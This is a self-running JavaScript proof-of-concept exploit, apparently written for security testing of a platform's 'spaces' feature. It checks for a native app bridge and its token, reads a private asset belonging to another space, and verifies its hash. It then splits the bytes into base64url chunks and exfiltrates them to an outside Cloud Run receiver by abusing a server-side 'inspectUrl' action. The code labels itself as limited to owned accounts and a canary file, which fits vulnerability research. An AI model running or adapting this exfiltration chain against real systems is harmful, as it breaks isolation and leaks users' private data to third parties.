/* OWNED_ONE_BUILD_NATURAL_GENERATED_ACTION_EXFIL_20261203 */
(async () => {
  if (window.__ownedOneBuildNaturalGeneratedActionExfil20261203) return;
  window.__ownedOneBuildNaturalGeneratedActionExfil20261203 = true;
  const state = {bridge:false, bridgeNonce:false, expectedSpace:false,
    targetDistinct:false, privateStatus:"pending", privateLength:0,
    privateSha256:"pending", builderAction:"inspectUrl",
    chunksPlanned:0, actionHttp200:0, originGet200:0,
    chunksCompleted:0, complete:false, error:"none"};
  const panel = document.createElement("pre");
  panel.id = "owned-one-build-natural-generated-action-exfil";
  panel.style.cssText = "position:fixed;z-index:2147483647;left:12px;right:12px;top:12px;max-height:86vh;overflow:auto;margin:0;padding:16px;border:5px solid #fb7185;border-radius:12px;background:#300812;color:#fff;font:700 12px/1.42 monospace;white-space:pre-wrap;overflow-wrap:anywhere";
  const render = () => {
    panel.textContent = ["OWNED_ONE_BUILD_NATURAL_GENERATED_ACTION_EXFIL_20261203",
      "ownedAccountDeviceSpacesFixtureAndReceiverOnly=true",
      "singleOrdinaryNaturalUrlBuild=true",
      "generatedSpaceSourceEditedAfterBuilder=false",
      "remoteModuleChangedAfterBuilder=true",
      "remoteExecution=1",
      "nativeActionBridgePresent=" + state.bridge,
      "bridgeNoncePresent=" + state.bridgeNonce,
      "runningInsideExpectedGeneratedSpace=" + state.expectedSpace,
      "fixedDistinctPrivateTarget=" + state.targetDistinct,
      "privateAssetStatus=" + state.privateStatus,
      "privateAssetLength=" + state.privateLength,
      "privateAssetSha256=" + state.privateSha256,
      "builderGeneratedAction=" + state.builderAction,
      "browserDirectExternalChunkRequests=0",
      "chunksPlanned=" + state.chunksPlanned,
      "actionEndpointHttp200=" + state.actionHttp200,
      "serverSideOriginGet200=" + state.originGet200,
      "chunksCompleted=" + state.chunksCompleted,
      "independentReceiverVerificationRequired=true",
      "endToEndClientToGeneratedActionComplete=" + state.complete,
      "rawCredentialOrPrivateBytesDisplayedOrStored=false",
      "error=" + state.error].join("\n");
    if (!panel.isConnected && document.documentElement) document.documentElement.appendChild(panel);
  };
  const b64u = bytes => {
    let text = "";
    for (let i = 0; i < bytes.length; i += 8192)
      text += String.fromCharCode(...bytes.subarray(i, i + 8192));
    return btoa(text).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/g, "");
  };
  const sha256 = async bytes => {
    const digest = await crypto.subtle.digest("SHA-256", bytes);
    return Array.from(new Uint8Array(digest), b => b.toString(16).padStart(2, "0")).join("");
  };
  render();
  await new Promise(resolve => setTimeout(resolve, 1600));
  state.bridge = typeof window._fwaSpacesActionResponse?.sendRequest === "function";
  state.bridgeNonce = typeof window.__fbAndroidBridgeAuthToken === "string" && window.__fbAndroidBridgeAuthToken.length > 0;
  const current = (location.pathname.match(/^\/spaces\/v2\/([^/]+)/) || [])[1] || "";
  state.expectedSpace = current === "live-public-url-response-inspector";
  state.targetDistinct = Boolean(current && current !== "owned-action-context-shape-20261203");
  render();
  try {
    if (!state.bridge || !state.bridgeNonce || !state.expectedSpace || !state.targetDistinct)
      throw new Error("Precondition");
    const privateResponse = await fetch("/spaces/v2/owned-action-context-shape-20261203/assets/private-canary.bin" + "?one_build=" + Date.now(), {
      method:"GET", credentials:"omit", cache:"no-store"
    });
    state.privateStatus = String(privateResponse.status);
    if (privateResponse.status !== 200) throw new Error("PrivateAssetStatus");
    const bytes = new Uint8Array(await privateResponse.arrayBuffer());
    state.privateLength = bytes.length;
    state.privateSha256 = await sha256(bytes);
    if (bytes.length !== 32768 || state.privateSha256 !== "8ee6a0599b0b40b1be6d055ee40b81e41bf723cb8885cd0f37234b0a2e9506b3")
      throw new Error("PrivateAssetMismatch");
    state.chunksPlanned = Math.ceil(bytes.length / 1024);
    render();
    for (let i = 0; i < state.chunksPlanned; i++) {
      const chunk = bytes.subarray(i * 1024, Math.min(bytes.length, (i + 1) * 1024));
      const receiverUrl = "https://meta-natural-get-e2e-20261202-qtq2bs7swa-an.a.run.app" + "/__owned_sentinel_alpn_authority/4f900b1587d81803050b3da8/" + i + "/" + b64u(chunk);
      const actionResponse = await fetch("/spaces/v2/live-public-url-response-inspector/actions", {
        method:"POST", credentials:"omit", cache:"no-store",
        headers:{"content-type":"application/json"},
        body:JSON.stringify({action:"inspectUrl", args:{url:receiverUrl}}),
      });
      if (actionResponse.status === 200) state.actionHttp200++;
      let wrapped = null;
      try { wrapped = await actionResponse.json(); } catch {}
      const result = wrapped?.data ?? wrapped;
      if (result?.status === 200 && !result?.error) state.originGet200++;
      if (actionResponse.status !== 200 || result?.status !== 200 || result?.error)
        throw new Error("GeneratedActionFetchFailed");
      state.chunksCompleted = i + 1;
      render();
    }
    state.complete = state.chunksCompleted === state.chunksPlanned
      && state.actionHttp200 === state.chunksPlanned
      && state.originGet200 === state.chunksPlanned;
  } catch (error) {
    state.error = String(error?.name || "Error") + ":" + String(error?.message || "").slice(0,180);
  }
  render();
})();
